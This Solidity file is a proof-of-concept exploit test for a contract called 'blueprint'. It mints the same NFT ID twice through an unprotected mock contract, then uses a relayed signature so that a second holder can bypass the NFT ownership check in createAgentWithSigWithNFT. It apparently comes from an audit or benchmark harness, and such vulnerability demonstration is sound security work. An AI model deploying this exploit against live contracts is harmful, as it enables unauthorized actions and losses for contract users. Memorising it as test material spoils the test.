// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L04_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_434_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        SimpleNFT_434_L04_r1 nft = new SimpleNFT_434_L04_r1();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        nft.mint(alice, 123);
        bytes32 pid1 = keccak256("project1");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pid1, "proposal1", address(0), "url1", 123);

        address bob = vm.addr(0xB0B);
        nft.mint(bob, 123);

        bytes32 pid2 = keccak256("project2");
        string memory prop = "proposal2";
        string memory url = "url2";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid2, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        bytes32 reqId = blueprint.createAgentWithSigWithNFT(pid2, prop, address(0), url, sig, 123);
        assertTrue(reqId != bytes32(0), "bypass failed");
    }
}
